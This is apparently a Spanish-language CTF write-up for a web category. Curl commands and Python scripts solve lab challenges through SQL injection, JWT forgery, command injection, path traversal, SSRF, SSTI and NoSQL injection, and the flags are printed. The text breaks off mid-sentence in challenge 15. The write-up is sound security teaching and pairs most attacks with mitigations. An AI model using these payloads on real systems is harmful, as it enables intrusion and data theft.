---
title: "BitBastion CTF — Web"
image:
  path: /assets/img/bitbastion/web.png
  alt: "BitBastion CTF — Web"
date: 2026-12-09 08:30:00 -0300
categories: [CTF, BitBastion]
tags: [ctf, web, source-code, robots, cookies, sqli, idor, headers, path-traversal, command-injection, jwt, ssrf, ssti, xss, xxe, nosql, mass-assignment, open-redirect, deserialization, file-upload, blind-sqli]
description: "Writeup técnico de la categoría Web del CTF BitBastion (24 retos): desde ver el código fuente hasta la cadena 'La Fortaleza' de 300 puntos (SQLi → hash débil → JWT con kid → SSRF → SSTI), pasando por cookies falsificadas, IDOR, path traversal, inyección de comandos, JWT (alg:none y RS256→HS256), open redirect, mass assignment, NoSQL, SQLi ciega, .git expuesto, SSRF, XXE, XSS, SSTI, deserialización y subida de archivos."
---

> Writeups de la categoría **Web** del **CTF de BitBastion**, la más grande (24 retos). La
> categoría Web va de lo trivial (ver el código fuente) a **"La Fortaleza"**, un reto de 300
> puntos que encadena seis vulnerabilidades reales donde ninguna sirve sola. Alrededor, casi todo el catálogo clásico: SQLi (también a ciegas),
> IDOR, XSS, SSRF, XXE, SSTI, JWT, deserialización insegura, subidas de archivos… Para cada reto
> muestro el ataque con `curl` (la forma que se entiende de verdad) y, cuando hay que
> falsificar algo, el script en Python.
{: .prompt-info }

> Los archivos de estos retos (con su `docker-compose.yml`) están en el repositorio público
> [`b4rp/bitbastionctf`](https://github.com/b4rp/bitbastionctf), carpeta
> `ediciones/2026-2/web/`. Clónalo, copia `.env.example` a `.env` y corre
> `docker compose up -d --build`: cada reto queda en su propio contenedor y puerto (ver el
> README del repo), sin flags ni soluciones reales: esas están aquí, en el writeup.
{: .prompt-tip }

> En los ejemplos, `$URL` es la dirección propia de cada reto (la que muestra la plataforma), sin la
> barra final. Exporta la variable antes de empezar: `export URL="<dirección del reto>"`.
{: .prompt-tip }

## Índice

| # | Reto | Dificultad | Puntos | Vulnerabilidad |
| :-- | :--- | :--- | :-- | :--- |
| 01 | Inspector | Easy | 50 | Info en el código fuente |
| 02 | Robots | Easy | 50 | `robots.txt` revela rutas |
| 03 | Galletas | Medium | 100 | Cookie de sesión sin firmar |
| 04 | Login | Hard | 150 | SQL injection (bypass de login) |
| 05 | BitNotas | Hard | 150 | IDOR |
| 06 | Solo socios | Medium | 100 | Confianza en cabeceras HTTP |
| 07 | BitTienda | Medium | 100 | Validación solo en cliente |
| 08 | Documentos | Hard | 150 | Path traversal + filtro ingenuo |
| 09 | Diagnóstico de red | Hard | 150 | Inyección de comandos |
| 10 | Pase digital | Hard | 150 | JWT `alg: none` |
| 11 | **La Fortaleza** | Insane | 300 | SQLi → hash → JWT `kid` → SSRF → SSTI |
| 12 | Salida segura | Easy | 50 | Open redirect (filtro por subcadena) |
| 13 | Tu perfil | Medium | 100 | Asignación masiva (mass assignment) |
| 14 | Acceso del club | Medium | 100 | Inyección NoSQL (`$ne`) |
| 15 | ¿Eres socio? | Hard | 150 | SQLi a ciegas (oráculo booleano) |
| 16 | El pase VIP | Hard | 150 | JWT: confusión RS256 → HS256 |
| 17 | Despliegue descuidado | Medium | 100 | Directorio `.git/` expuesto |
| 18 | Vista previa | Medium | 100 | SSRF (bypass de loopback) |
| 19 | Ficha de socio | Hard | 150 | XXE (entidad externa) |
| 20 | Buscador curioso | Medium | 100 | XSS reflejado (bypass de filtro) |
| 21 | Libro de visitas | Medium | 100 | XSS almacenado (robo de cookie) |
| 22 | Tarjeta de bienvenida | Hard | 150 | SSTI (inyección de plantilla) |
| 23 | Preferencias | Hard | 150 | Deserialización insegura (`__reduce__`) |
| 24 | Foto de perfil | Medium | 100 | Subida con doble extensión |

---

## 01 — Inspector (50 pts)

> *El desarrollador dejó la flag "escondida" en el código... repartida en tres pedazos.*

La primera regla de la web: **el código fuente que llega al navegador es tuyo**. HTML, CSS y
JavaScript son texto plano que puedes leer. La flag está en tres comentarios: uno en el HTML,
otro en el CSS y otro en el JS.

```bash
# 1) Comentario en el HTML (Ctrl+U en el navegador hace lo mismo).
curl -s "$URL/" | grep -i "parte 1"

# 2) Comentario en la hoja de estilos.
curl -s "$URL/static/style.css" | grep -i "parte 2"

# 3) Comentario en el JavaScript.
curl -s "$URL/static/app.js" | grep -i "parte 3"
```

Se concatenan las tres partes en orden.

### Flag

```text
BitBastion{3l_c0d1g0_fu3nt3_n0_m13nt3}
```

> "Esconder" algo en el cliente no esconde nada. Toda la lógica y los datos sensibles van en
> el servidor.
{: .prompt-warning }

---

## 02 — Robots (50 pts)

> *Le pedimos a Google que no indexe nuestra zona secreta.*

El archivo `robots.txt` le dice a los buscadores qué **no** indexar... y de paso **publica la
lista de rutas que querías ocultar**. No es un control de acceso, es una señal.

```bash
# El archivo vive siempre en la raíz del sitio.
curl -s "$URL/robots.txt"
# User-agent: *
# Disallow: /zona-secreta-de-la-directiva/

# Visitar la ruta "prohibida" y seguir el enlace que lleva a la flag.
curl -s "$URL/zona-secreta-de-la-directiva/"
curl -s "$URL/zona-secreta-de-la-directiva/flag.txt"
```

### Flag

```text
BitBastion{l0s_r0b0ts_h4bl4n_d3m4s14d0}
```

> `robots.txt` es una **sugerencia** para los crawlers, no un muro. Lo que debe ser privado
> se protege con autenticación, no listándolo en un archivo público.
{: .prompt-warning }

---

## 03 — Galletas (100 pts)

> *El panel solo muestra la flag a los administradores. Tú solo eres un humilde invitado...
> ¿o no?*

La pista ("un valor que termina en `=`") delata un **base64**. La cookie de sesión es un JSON
codificado en base64, **sin firma**: el servidor confía en lo que diga la cookie. Si la
decodifico, veo algo como `{"usuario": "invitado", "admin": false}`. Basta cambiar `admin` a
`true` y recodificar.

```bash
# 1) Ver la cookie original.
curl -s -i "$URL/" | grep -i set-cookie

# 2) Decodificarla (es base64 de un JSON).
echo "<valor_de_la_cookie>" | base64 -d
# {"usuario": "invitado", "admin": false}

# 3) Forjar una cookie de admin.
FORJADA=$(echo -n '{"usuario": "invitado", "admin": true}' | base64 -w0)

# 4) Enviarla.
curl -s "$URL/" --cookie "sesion=$FORJADA" | grep -i bitbastion
```

En Python, para que no falle el padding del base64:

```python
import base64
import json
import requests

url = "http://localhost:8003"   # <-- cambia esto por la URL de tu despliegue

# JSON de admin -> base64 (así lo espera el servidor).
payload = {"usuario": "invitado", "admin": True}
cookie = base64.b64encode(json.dumps(payload).encode()).decode()

r = requests.get(url + "/", cookies={"sesion": cookie})
print([l for l in r.text.splitlines() if "BitBastion{" in l])
```

### Flag

```text
BitBastion{g4ll3t4s_s1n_f1rm4r}
```

> El estado de sesión en el cliente debe ir **firmado** (y validado en el servidor): un JWT
> con firma, o una cookie de sesión firmada como la de Flask. Sin firma, el cliente edita su
> propio rol.
{: .prompt-warning }

---

## 04 — Login (150 pts)

> *Solo el usuario `admin` ve la flag, y su contraseña es larguísima y aleatoria. Por suerte,
> no hace falta adivinarla.*

El login construye la consulta SQL concatenando lo que escribes:

```sql
SELECT * FROM usuarios WHERE usuario = '<usuario>' AND password = '<password>';
```

Con una comilla simple rompo la cadena e **inyecto lógica**. El payload clásico en el campo
usuario:

```text
' OR 1=1 --
```

La consulta queda:

```sql
SELECT * FROM usuarios WHERE usuario = '' OR 1=1 --' AND password = 'x';
```

`OR 1=1` es siempre verdadero y `--` comenta el resto (la comprobación de la contraseña). La
consulta devuelve la primera fila (normalmente `admin`) y entras.

```bash
curl -s "$URL/" \
  --data-urlencode "usuario=' OR 1=1 --" \
  --data-urlencode "password=x" \
  -c cookies.txt -L | grep -i bitbastion
```

```python
import requests

url = "http://localhost:8004"   # <-- cambia esto por la URL de tu despliegue
s = requests.Session()
# El payload entra por el campo 'usuario'; la contraseña da igual.
r = s.post(url + "/", data={"usuario": "' OR 1=1 --", "password": "x"})
print([l for l in r.text.splitlines() if "BitBastion{" in l])
```

### Flag

```text
BitBastion{sql1_3l_cl4s1c0_0r_1_1}
```

> **Mitigación:** **consultas parametrizadas** (prepared statements). Nunca concatenar input
> en SQL. `cursor.execute("... WHERE usuario=? AND password=?", (u, p))` hace que la comilla
> sea un dato, no código.
{: .prompt-warning }

---

## 05 — BitNotas (150 pts)

> *Iniciaste sesión como `recluta` y ves tus notas. Las de los demás son privadas...
> supuestamente.*

Tus notas están en URLs como `$URL/nota/3`. El servidor comprueba que estés logueado, pero
**no** que la nota sea tuya: sirve cualquier `id` que pidas. Es un **IDOR** (Insecure Direct
Object Reference). Cambiando el número se leen las notas ajenas.

```bash
# Recorrer los ids y quedarse con la nota que contiene la flag.
for i in $(seq 1 50); do
  curl -s "$URL/nota/$i" | grep -l bitbastion >/dev/null && \
  echo "nota $i:" && curl -s "$URL/nota/$i" | grep -i bitbastion
done
```

```python
import requests

url = "http://localhost:8005"   # <-- cambia esto por la URL de tu despliegue
for i in range(1, 100):
    r = requests.get(f"{url}/nota/{i}")
    if "BitBastion{" in r.text:
        print(i, [l for l in r.text.splitlines() if "BitBastion{" in l])
        break
```

### Flag

```text
BitBastion{1d0r_n0t4s_4j3n4s}
```

> **Mitigación:** autorización **por objeto**: al servir la nota `N`, comprobar que
> `nota.propietario == usuario_actual`. Autenticar no es autorizar.
{: .prompt-warning }

---

## 06 — Solo socios (100 pts)

> *El portal exige su propio navegador y que llegues desde el lugar correcto. ¿Y cómo sabe el
> servidor quién eres?*

Lo sabe por las **cabeceras HTTP**, que las pone el cliente... y el cliente puede escribir lo
que quiera. El servidor exige un `User-Agent` concreto (`BitNavegador/1.0`) y un `Referer`
interno. Con `curl` los falsifico:

```bash
curl -s "$URL/" \
  -A "BitNavegador/1.0" \
  -e "https://intranet.bitbastion.example/" \
  | grep -i bitbastion
```

- `-A` fija el `User-Agent`.
- `-e` fija el `Referer`.

### Flag

```text
BitBastion{l4s_c4b3c3r4s_m13nt3n}
```

> **Mitigación:** las cabeceras son **datos controlados por el cliente**: nunca sirven como
> control de seguridad. Para restringir acceso: autenticación real (sesión/token), no un
> `User-Agent`.
{: .prompt-warning }

---

## 07 — BitTienda (100 pts)

> *La tienda vende la flag por 5000 BitCoins. Tú tienes 100. No hay forma honrada de juntar
> la diferencia.*

La forma **deshonrada**: el HTML limita la cantidad a un mínimo de 1, pero el servidor no lo
revalida. Si "compro" una cantidad **negativa** de un producto barato, el total es negativo y
me **suma** saldo (como una devolución de algo que nunca compré). Con saldo suficiente, compro
la flag.

```bash
# 1) "Comprar" -100 tazas: el total negativo infla el saldo.
curl -s -L "$URL/" -c cookies.txt \
  --data-urlencode "producto=taza" \
  --data-urlencode "cantidad=-100"

# 2) Ahora sí, comprar la flag.
curl -s -L "$URL/" -b cookies.txt -c cookies.txt \
  --data-urlencode "producto=flag" \
  --data-urlencode "cantidad=1" | grep -i bitbastion
```

### Flag

```text
BitBastion{c4nt1d4d_n3g4t1v4_3s_pl4t4}
```

> **Mitigación:** validar **en el servidor** (cantidad > 0, precio desde la base, no desde el
> formulario). La validación en el navegador es cosmética; se salta con `curl` o Burp.
{: .prompt-warning }

---

## 08 — Documentos (150 pts)

> *Los documentos reservados están en otra carpeta, y el programador asegura que su filtro
> impide llegar hasta ellos.*

Un **path traversal**: el servidor abre `documentos/<archivo>` y, para evitar `../`, aplica un
filtro que **borra `../` una sola vez** y sin repetir. Ese filtro es ingenuo: si meto `../`
*dentro* de `....//`, al borrar el `../` central queda... `../`.

```text
Entrada:        ....//
Quita "../":    .. + / /   ->  "../"   (reaparece tras el filtrado)
```

Encadenando `....//` subo de directorio y llego a `privado/flag.txt`:

```bash
curl -s "$URL/ver" --data-urlencode "archivo=....//privado/flag.txt" -G
# (-G manda los datos como query string: ?archivo=....//privado/flag.txt)
```

### Flag

```text
BitBastion{p4th_tr4v3rs4l_y_f1ltr0_t0nt0}
```

> **Mitigación:** no "limpiar" rutas con reemplazos. Resolver la ruta absoluta
> (`os.path.realpath`) y comprobar que **sigue dentro** del directorio permitido
> (`ruta.startswith(base)`). Mejor aún: servir por **lista blanca** de nombres, nunca por
> ruta del usuario.
{: .prompt-warning }

---

## 09 — Diagnóstico de red (150 pts)

> *Una herramienta interna para hacer ping a un equipo. Solo hace ping... ¿verdad?*

El servidor construye un comando de shell con tu entrada, algo como `ping -c 1 <host>`. Eso es
**inyección de comandos**. El filtro bloquea el `;`, pero no es la única forma de encadenar
órdenes en shell: `&&` (ejecuta la segunda si la primera va bien), `||`, `|`, o `$(...)`
siguen disponibles.

```bash
# host = "127.0.0.1 && cat boveda/flag.txt"
curl -s "$URL/" --data-urlencode "host=127.0.0.1 && cat boveda/flag.txt" | grep -i bitbastion
```

El comando ejecutado en el servidor queda:

```bash
ping -c 1 127.0.0.1 && cat boveda/flag.txt
```

### Flag

```text
BitBastion{1ny3cc10n_d3_c0m4nd0s}
```

> **Mitigación:** no pasar input a una shell. Usar APIs que no invoquen shell
> (`subprocess.run(["ping", "-c", "1", host], shell=False)`) y validar `host` con una lista
> blanca estricta (IP/hostname). Una *deny-list* de caracteres siempre se queda corta.
{: .prompt-warning }

---

## 10 — Pase digital (150 pts)

> *Cada socio entra con un pase firmado digitalmente. Tu pase es de visitante y la sala solo
> se abre para la directiva.*

El pase es un **JWT**: tres partes en base64url separadas por puntos (`cabecera.payload.firma`).
La cabecera declara el algoritmo de firma. La vulnerabilidad es el clásico **`alg: none`**: si
el servidor acepta ese valor, no verifica ninguna firma, así que puedo forjar el payload que
quiera (rol `directiva`) y dejar la firma vacía.

```python
import base64
import json
import requests

url = "http://localhost:8010/"   # <-- cambia esto por la URL de tu despliegue

def b64url(d):
    # base64url SIN relleno '=', como exige el formato JWT.
    return base64.urlsafe_b64encode(json.dumps(d).encode()).decode().rstrip("=")

cabecera = {"alg": "none", "typ": "JWT"}
payload = {"socio": "yo", "rol": "directiva"}

# Token con firma vacía: cabecera.payload.  (nota el punto final, sin firma)
token = b64url(cabecera) + "." + b64url(payload) + "."

r = requests.get(url, cookies={"pase": token})
print([l for l in r.text.splitlines() if "BitBastion{" in l])
```

Equivalente con `curl` (token ya construido):

```bash
curl -s "$URL/" --cookie "pase=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzb2NpbyI6InlvIiwicm9sIjoiZGlyZWN0aXZhIn0." | grep -i bitbastion
```

### Flag

```text
BitBastion{jwt_4lg_n0n3_s1n_f1rm4}
```

> **Mitigación:** fijar el algoritmo esperado al verificar
> (`jwt.decode(token, clave, algorithms=["HS256"])`) y **rechazar `none`**. Nunca dejar que el
> token elija cómo se valida a sí mismo.
{: .prompt-warning }

---

## 11 — La Fortaleza (300 pts)

> *El reto más difícil del CTF. No es una vulnerabilidad: son varias, una detrás de otra. Cada
> muralla se abre con lo que consigas en la anterior; ninguna por separado te da la flag.*

Este es el reto insignia. Una **única flag** al final de **seis murallas** encadenadas, y cada
una reutiliza —combinada— una técnica que ya apareció suelta en otro reto del CTF:

```text
Muralla 1  Reconocimiento
Muralla 2  SQL injection por UNION, con comentarios en vez de espacios  (cf. 04-login)
Muralla 3  Romper un hash MD5 débil con diccionario                      (cf. misc/02-zip)
Muralla 4  JWT con 'kid' vulnerable a path traversal → key confusion     (cf. 08 + 10)
Muralla 5  SSRF esquivando un filtro de loopback                         (nuevo)
Muralla 6  SSTI en un mini-intérprete de plantillas, con filtro de palabras (nuevo)
```

La flag solo aparece al atravesar las seis. Vamos una por una.

### Muralla 1 — Reconocimiento

La primera pista (20 pts) dice: *mira lo que la página te deja sin pedir nada — código fuente,
mensajes de error, nombres de archivo*. Explorando `/fortaleza/` se descubren los endpoints:

- `/fortaleza/tablon?q=` — un buscador en el tablón de anuncios (entrada de la SQLi).
- `/fortaleza/acceso` — login de guardia (usuario + clave).
- `/fortaleza/mensajero` — herramienta que solo pueden usar los **capitanes**.
- `/fortaleza/publico/estandarte.txt` — un archivo público (importante para la muralla 4).

### Muralla 2 — SQLi por UNION con comentarios en línea

El buscador arma la consulta concatenando tu entrada, con un filtro de palabras:

```python
# fortaleza_basedatos.py (lado servidor)
FILTRO = re.compile(r"union\s+select|drop\s+table|;", re.I)   # bloquea la forma "de libro"

def buscar(q):
    if FILTRO.search(q):
        return [], True
    consulta = f"SELECT titulo, cuerpo FROM anuncios WHERE titulo LIKE '%{q}%' OR cuerpo LIKE '%{q}%'"
    return conexion().execute(consulta).fetchall(), False
```

Hay además un **autorizador de SQLite** que deja la conexión en solo-lectura (igual que en
*Login*), así que no se puede escribir ni llamar funciones peligrosas. El objetivo es leer la
tabla `miembros (usuario, clave_md5)` con un **UNION SELECT**.

El filtro bloquea `union\s+select` (con espacios). Pero SQL no exige que los separadores sean
espacios: un **comentario en línea `/**/`** sirve de separador y no es un espacio, así que
`UNION/**/SELECT` esquiva el regex. El payload:

```sql
zz%'/**/UNION/**/SELECT/**/usuario,clave_md5/**/FROM/**/miembros--
```

La consulta resultante cierra el `LIKE` y añade nuestra fila:

```sql
SELECT titulo, cuerpo FROM anuncios
WHERE titulo LIKE '%zz%'/**/UNION/**/SELECT/**/usuario,clave_md5/**/FROM/**/miembros--%' ...
```

```bash
curl -s -G "$URL/tablon" \
  --data-urlencode "q=zz%'/**/UNION/**/SELECT/**/usuario,clave_md5/**/FROM/**/miembros--"
# ... centinela  ->  5f4dcc3b5aa765d61d8327deb882cf99 (un MD5 de 32 hex)
```

Obtenemos el usuario **`centinela`** y su **hash MD5**.

> **Mitigación:** consultas parametrizadas (no concatenar), y nunca confiar en una *deny-list*
> de palabras: `/**/`, mayúsculas mezcladas, codificaciones... siempre hay una forma de
> escribirlo distinta.
{: .prompt-warning }

### Muralla 3 — Romper el hash MD5

MD5 es rápido y sin sal: un hash de una contraseña débil cae con un diccionario (como en *Caja
fuerte*). La contraseña de `centinela` es `trustno1`, que está en cualquier lista.

```python
import hashlib

md5_centinela = "<el hash de la muralla 2>"
diccionario = ["123456", "password", "qwerty123", "dragon", "princess", "trustno1", "superman1"]

clave = None
for candidata in diccionario:
    if hashlib.md5(candidata.encode()).hexdigest() == md5_centinela:
        clave = candidata
        break
print(clave)   # trustno1
```

Con `usuario=centinela` y `clave=trustno1` hacemos login en `/fortaleza/acceso` y recibimos un
**pase** (un JWT en la cookie `fortaleza`). Pero su rango es `centinela`, **no** `capitan`: aún
no podemos usar el Mensajero.

> **Mitigación:** nunca MD5/SHA para contraseñas. bcrypt/scrypt/Argon2 con sal.
{: .prompt-warning }

### Muralla 4 — JWT con `kid` + path traversal (key confusion)

El pase es un JWT propio, pero con una vuelta de tuerca: la cabecera lleva un **`kid`** (key
id) que indica **de qué archivo** sacar la llave de firma. El servidor resuelve esa ruta pero
**no comprueba que siga dentro de la carpeta de llaves** — el mismo descuido que el path
traversal de *Documentos*.

```python
# fortaleza_acceso.py (lado servidor)
CARPETA_LLAVES = "/fortaleza/llaves"
ARCHIVOS = {
    f"{CARPETA_LLAVES}/guardia.key": SECRETO_REAL,                 # secreta
    "/fortaleza/publico/estandarte.txt": b"*** BASTION DEL CLUB ***\n...",   # ¡pública!
}

def leer_pase(token):
    cab64, cuerpo64, firma = token.split(".")
    cabecera = json.loads(des_b64(cab64))
    if cabecera.get("alg") != "HS256":
        return None
    kid = str(cabecera.get("kid", ""))[:200]
    # BUG: normaliza la ruta pero NUNCA exige que siga bajo CARPETA_LLAVES
    ruta = posixpath.normpath(posixpath.join(CARPETA_LLAVES, kid))
    llave = ARCHIVOS.get(ruta)
    ...
    esperada = b64(hmac.new(llave, f"{cab64}.{cuerpo64}".encode(), hashlib.sha256).digest())
    if not hmac.compare_digest(firma, esperada):
        return None
    ...
```

La idea: apuntar `kid` a un archivo **cuyo contenido yo conozco**. Con
`kid = "../publico/estandarte.txt"`, la ruta se resuelve a `/fortaleza/publico/estandarte.txt`
(sale de la carpeta de llaves). Como ese archivo es **público**, puedo descargarlo, usar sus
bytes como clave HMAC y **firmar yo mismo** un pase con `rango: capitan`. El servidor validará
la firma con esa misma llave pública → la dará por buena. Esto es **key confusion**: el token
elige con qué llave se valida, y yo controlo esa llave.

```python
import base64, hashlib, hmac, json
import requests

base = "http://localhost:8011/fortaleza/"   # <-- cambia esto por la URL de tu despliegue
s = requests.Session()
# (ya hicimos login como centinela en la muralla 3 con esta sesión)

def b64url(d):
    if isinstance(d, bytes):
        raw = d
    else:
        raw = json.dumps(d, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")

# 1) Descargar el archivo público que usaremos como "llave".
estandarte = s.get(base + "publico/estandarte.txt").content

# 2) Forjar el pase: kid sale de la carpeta de llaves hacia el archivo público.
cabecera = b64url({"alg": "HS256", "kid": "../publico/estandarte.txt"})
cuerpo = b64url({"usuario": "yo", "rango": "capitan"})
firma = b64url(hmac.new(estandarte, f"{cabecera}.{cuerpo}".encode(), hashlib.sha256).digest())

# 3) Instalar el pase forjado en la cookie 'fortaleza'.
s.cookies.clear()   # descartar la cookie del login: si no, el servidor leería esa y no la nuestra
s.cookies.set("fortaleza", f"{cabecera}.{cuerpo}.{firma}")
```

Ya somos **capitán**: el Mensajero nos deja pasar.

> **Mitigación:** tras resolver `kid`, exigir que la ruta siga bajo la carpeta permitida
> (`realpath` + `startswith`), o —mejor— no dejar que el token elija la llave: usar un
> *key id* contra un **conjunto cerrado** de claves del servidor.
{: .prompt-warning }

### Muralla 5 — SSRF esquivando el filtro de loopback

El Mensajero reenvía una petición a un servicio **interno** que vive en `127.0.0.1:9000`. Un
filtro bloquea las dos formas obvias de loopback, pero la capa de abajo entiende **muchas más**:

```python
# fortaleza_mensajero.py (lado servidor)
BLOQUEADOS = re.compile(r"localhost|127\.0\.0\.1", re.I)   # solo las dos formas "de libro"

def enviar(url):
    if BLOQUEADOS.search(url):
        return "Destino no permitido ...", False
    p = urlparse(url)
    ...
    # es_loopback() reconoce 127.1, decimal, hex, octal, ::1, etc.
    if not es_loopback(p.hostname) or (p.port or 80) != 9000:
        return "... fuera de la red interna.", False
    ...
```

El desajuste es la vulnerabilidad: el filtro mira el texto literal `127.0.0.1`, pero
`es_loopback()` expande formas abreviadas. `127.1` **no** coincide con el regex, pero se expande
a `127.0.0.1` (la regla de `inet_aton`: el último trozo absorbe los bits que faltan). Así que
`http://127.1:9000/` pasa el filtro **y** llega al servicio interno. Otras formas que valen:
`http://0x7f.0.0.1:9000/`, `http://2130706433:9000/` (decimal), `http://[::1]:9000/`.

### Muralla 6 — SSTI en el mini-intérprete, con el filtro partido

El servicio interno (`/sello`) trata el parámetro `nombre` como una **plantilla**: si viene
entre {% raw %}`{{ }}`{% endraw %}, evalúa la expresión de dentro con un mini-intérprete propio (parecido a Jinja2
pero cerrado: solo enteros, cadenas, `+ - * /` y un objeto `self` navegable con `.` y `[]`).

{% raw %}
```python
# fortaleza_mensajero.py (lado servidor)
OBJETO = {"__tipo__": "guardian", "config": {"FLAG": FLAG}}
FILTRO_PLANTILLA = re.compile(r"config|flag", re.I)   # mira el TEXTO crudo, no la clave resuelta

def sello(nombre):
    m = re.fullmatch(r"\{\{(.*)\}\}", (nombre or "").strip())
    if not m:
        return f"Sello emitido para: {nombre}" ...
    expr = m.group(1)
    if FILTRO_PLANTILLA.search(expr):
        return "Esa consulta queda prohibida para el sello."
    resultado = _evaluar(expr)   # soporta self, índices [...] y concatenación de strings con +
    ...
```
{% endraw %}

La flag está en `self['config']['FLAG']`. Pero el filtro prohíbe las palabras `config` y `flag`
en el **texto crudo** de la expresión. Como el intérprete sabe **concatenar cadenas con `+`**,
parto las palabras: `'con'+'fig'` no contiene la subcadena `config`, así que el filtro no la
ve, pero el intérprete la reconstruye antes de indexar:

{% raw %}
```text
{{self['con'+'fig']['FL'+'AG']}}
```
{% endraw %}

El último detalle, puramente de transporte: ese `+` interno hay que mandarlo **codificado**
(`%2B`), o se pierde convertido en espacio por el camino. Y como viaja dentro de otra URL (la
del SSRF), queda **doblemente codificado**: una capa la deshace el Mensajero al recibir el
formulario, y la otra su propio `parse_qs` al leer la URL interna.

### Exploit de extremo a extremo

Juntando las seis murallas (versión legible del `solve.py` verificado):

{% raw %}
```python
"""Resuelve La Fortaleza de punta a punta, muralla por muralla."""
import base64
import hashlib
import hmac
import json
import re
import urllib.parse

import requests

base = "http://localhost:8011/fortaleza/"   # <-- cambia esto por la URL de tu despliegue
s = requests.Session()

def b64url(d):
    if isinstance(d, bytes):
        raw = d
    else:
        raw = json.dumps(d, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")

# --- Muralla 2: SQLi por UNION, con /**/ en lugar de espacios ---
inyeccion = "zz%'/**/UNION/**/SELECT/**/usuario,clave_md5/**/FROM/**/miembros--"
volcado = s.get(base + "tablon", params={"q": inyeccion}).text
md5_centinela = re.search(r"centinela</b>.*?([0-9a-f]{32})", volcado).group(1)

# --- Muralla 3: romper el MD5 con un diccionario corto ---
diccionario = ["123456", "password", "qwerty123", "dragon", "princess", "trustno1", "superman1"]
clave = None
for candidata in diccionario:
    if hashlib.md5(candidata.encode()).hexdigest() == md5_centinela:
        clave = candidata
        break
s.post(base + "acceso", data={"usuario": "centinela", "clave": clave})

# --- Muralla 4: JWT con kid → archivo público → firmamos un pase de capitán ---
estandarte = s.get(base + "publico/estandarte.txt").content
cabecera = b64url({"alg": "HS256", "kid": "../publico/estandarte.txt"})
cuerpo = b64url({"usuario": "yo", "rango": "capitan"})
firma = b64url(hmac.new(estandarte, f"{cabecera}.{cuerpo}".encode(), hashlib.sha256).digest())
s.cookies.clear()   # descartar la cookie del login: si no, el servidor leería esa y no la nuestra
s.cookies.set("fortaleza", f"{cabecera}.{cuerpo}.{firma}")

# --- Murallas 5 y 6: SSRF (127.1 esquiva el filtro) + SSTI (palabras partidas) ---
# La expresión se codifica una vez (quote); el '+' interno queda como %2B. La capa de
# POST añade la segunda codificación que el parse_qs interno del Mensajero deshará.
expresion = urllib.parse.quote("{{self['con'+'fig']['FL'+'AG']}}", safe="")
url_interna = f"http://127.1:9000/sello?nombre={expresion}"
respuesta = s.post(base + "mensajero", data={"url": url_interna}).text

print(re.search(r"BitBastion\{[^}]+\}", respuesta).group(0))
```
{% endraw %}

```bash
python solve_fortaleza.py
# BitBastion{un1on_md5_kid_ssrf_ssti_t0d0_junt0}
```

### Flag

```text
BitBastion{un1on_md5_kid_ssrf_ssti_t0d0_junt0}
```

> **Nota de diseño:** el "sello" es un intérprete de plantillas **cerrado** a propósito (sin
> `eval`/`exec` reales): se puede leer la flag del objeto `self`, pero no hay forma de tocar el
> sistema operativo real. En un SSTI contra Jinja2 de verdad, el mismo tipo de expresión
> ({% raw %}`{{ ''.__class__.__mro__[1].__subclasses__() ... }}`{% endraw %}) sí lleva a ejecución de comandos; por
> eso el SSTI es tan peligroso y por eso aquí el sandbox es simulado.
{: .prompt-tip }

---

> Cada reto tiene su propia dirección en la plataforma: en los comandos es siempre `$URL`.
{: .prompt-tip }

## 12 — Salida segura (50 pts)

> *El portal del club te devuelve a casa «de forma segura»: solo deja redirigir a
> bitbastion.club. Si consigues mandar a un visitante FUERA del club, la puerta se abre.*

**Open redirect.** El «filtro de seguridad» no comprueba el *dominio* de destino, sino que el
texto `bitbastion.club` **aparezca en alguna parte** de la URL. Basta colarlo en el `?query`
(o en la ruta) de un dominio que controlemos: el filtro lo ve y da el visto bueno, pero el
navegador redirige al dominio real.

```bash
# bitbastion.club va en el query -> pasa el filtro, pero el host real es visitante.example
curl -s "$URL/ir?a=https%3A%2F%2Fvisitante.example%2F%3Fvuelve%3Dbitbastion.club"
```

### Flag

```text
BitBastion{r3d1r3cc10n_4b13rt4_p0r_subc4d3n4}
```

> Lección: validar URLs por «¿contiene esta cadena?» es un coladero. Hay que parsear la URL y
> comprobar el **host** contra una lista blanca exacta (`urlparse(u).hostname == "bitbastion.club"`),
> o directamente no aceptar destinos externos.
{: .prompt-warning }

---

## 13 — Tu perfil (100 pts)

> *Crea tu ficha de socio con tu nombre, lema y color. El panel de la directiva solo lo ve
> quien tiene el rol «directiva»… y a ti el sistema solo te deja ser «socio».*

**Asignación masiva (mass assignment).** El formulario solo muestra `nombre`, `lema` y
`color`, pero el servidor vuelca **todos** los campos recibidos sobre el objeto de usuario sin
lista blanca. Añadimos un `rol=directiva` que el formulario nunca mostró:

```bash
curl -s -c galletas.txt "$URL/guardar" --data "nombre=intruso&rol=directiva"
curl -s -b galletas.txt "$URL/"       # ahora el panel de la directiva es visible
```

### Flag

```text
BitBastion{m4ss_4ss1gnm3nt_c0l4_3l_r0l}
```

> Lección: nunca vuelques el cuerpo de la petición entero sobre el modelo. Usa una lista blanca
> de campos editables por el usuario; `rol`, `is_admin`, `saldo`… se fijan en el servidor.
{: .prompt-warning }

---

## 14 — Acceso del club (100 pts)

> *El portal de acceso guarda a los socios en una base de datos de documentos, y su API acepta
> JSON. Solo la cuenta «admin» ve la flag, y su contraseña es aleatoria. ¿Y si no hiciera falta
> saber la contraseña?*

**Inyección NoSQL.** La API acepta `application/json` y usa el valor de `clave` tal cual en la
consulta. Si en vez de una cadena enviamos un **operador** tipo Mongo, `{"$ne": "x"}`
(«distinto de x»), la condición es siempre verdadera y el login no necesita la contraseña:

```bash
curl -s "$URL/login" -H "Content-Type: application/json" \
     --data '{"usuario":"admin","clave":{"$ne":"x"}}'
```

### Flag

```text
BitBastion{n0sql_1ny3ct10n_c0n_oper4d0r_ne}
```

> Lección: trata el JSON de entrada como datos, no como estructura de consulta. Fuerza los
> campos a `str`, rechaza objetos donde esperas texto y usa consultas parametrizadas también en
> NoSQL.
{: .prompt-warning }

---

## 15 — ¿Eres socio? (150 pts)

> *Un buscador comprueba si un nombre pertenece a un socio del club y solo responde afirmativo o
> negativo. Nunca muestra datos… pero esa respuesta de SÍ/NO ya es suficiente.*

**SQL injection a ciegas (blind, booleana).** El parámetro `?u` es inyectable pero no devuelve
filas: solo «Afirmativo» o «Negativo». Esa única respuesta es un **oráculo booleano**. Con
